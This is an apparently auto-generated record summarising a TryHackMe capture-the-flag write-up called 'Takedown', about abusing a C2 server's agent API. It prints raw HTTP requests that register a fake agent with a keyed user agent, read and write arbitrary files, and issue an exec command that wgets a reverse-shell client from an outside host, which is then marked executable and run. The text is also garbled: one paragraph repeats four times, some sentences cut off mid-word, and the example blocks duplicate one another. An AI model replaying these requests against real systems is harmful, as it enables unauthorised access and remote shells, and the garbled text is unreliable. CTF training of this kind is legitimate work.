# Takedown

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B91B0FC321B0E71`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/takedown.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/takedown.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

The key to all of these is the 'keyed' user agent, which must be present or the request will be rejected. Registering a new agent: Reading commands to invoke from the c2 (not necessary for walkthrough): Reading arbitrary files on the c2: Writing arbitrary files on the c2 (not necessary for walkthrough): asking the webserver agent to download a revshell: exec is one of the c2 commands that invokes a system shell execute. the result is not returned. invoking the revshell above was done with exec chmod +x client && ./client.

## Concept

The key to all of these is the 'keyed' user agent, which must be present or the request will be rejected. Registering a new agent: Reading commands to invoke from the c2 (not necessary for walkthrough): Reading arbitrary files on the c2: Writing arbitrary files on the c2 (not necessary for walkthrough): asking the webserver agent to download a revshell: exec is one of the c2 commands that invokes a system shell execute. the result is not returned. invoking the revshell above was done with exec chmod +x client && ./client.

## Objective

Reproduce the documented solution for Takedown and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Example Web Requests to the C2 Server.
- Example Web Requests to the C2 Server. (command 2)

## Tools

wget, python, file, ghidra

## Phases

### analysis: Example Web Requests to the C2 Server.

The key to all of these is the 'keyed' user agent, which must be present or the request will be rejected. Registering a new agent: Reading commands to invoke from the c2 (not necessary for walkthrough): Reading arbitrary files on the c2: Writing arbitrary files on the c2 (not necessary for walkthrough): asking the webserver agent to download a revshell: exec is one of the c2 commands that invokes a system shell execute. the result is not returned. invoking the revshell above was done with exec c

Documented artifact:
GET /api/agents/fakeuid/command HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close

**Expected:** POST /api/agents/register HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close
Content-Type: application/json
Content-Length: 43

{"uid":"fakeuid","hostname":"fakehost"}
...
POST /api/agents/fakeuid/upload HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close
Content-Type: application/json
Content-Length: 22

{"file":"bar.txt"}
...
POST /api/agents/bmir-lkoz-mxkk-apfq/exec HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close
Content-Type: application/json
Content-Length: 48

{"cmd":"exec wget {target_ip}:1234/client"}

### analysis: Example Web Requests to the C2 Server. (command 2)

The key to all of these is the 'keyed' user agent, which must be present or the request will be rejected. Registering a new agent: Reading commands to invoke from the c2 (not necessary for walkthrough): Reading arbitrary files on the c2: Writing arbitrary files on the c2 (not necessary for walkthrough): asking the webserver agent to download a revshell: exec is one of the c2 commands that invokes a system shell execute. the result is not returned. invoking the revshell above was done with exec c

Documented artifact:
POST /api/agents/fakeuid/download HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close
Content-Type: application/json
Content-Length: 45

{"file":"test.txt",
"data":"test"
}

**Expected:** POST /api/agents/register HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close
Content-Type: application/json
Content-Length: 43

{"uid":"fakeuid","hostname":"fakehost"}
...
POST /api/agents/fakeuid/upload HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close
Content-Type: application/json
Content-Length: 22

{"file":"bar.txt"}
...
POST /api/agents/bmir-lkoz-mxkk-apfq/exec HTTP/1.1
Host: takedown.thm.local
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0 z.5.x.2.l.8.y.5
Connection: close
Content-Type: application/json
Content-Length: 48

{"cmd":"exec wget {target_ip}:1234/client"}

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/takedown.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/takedown.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
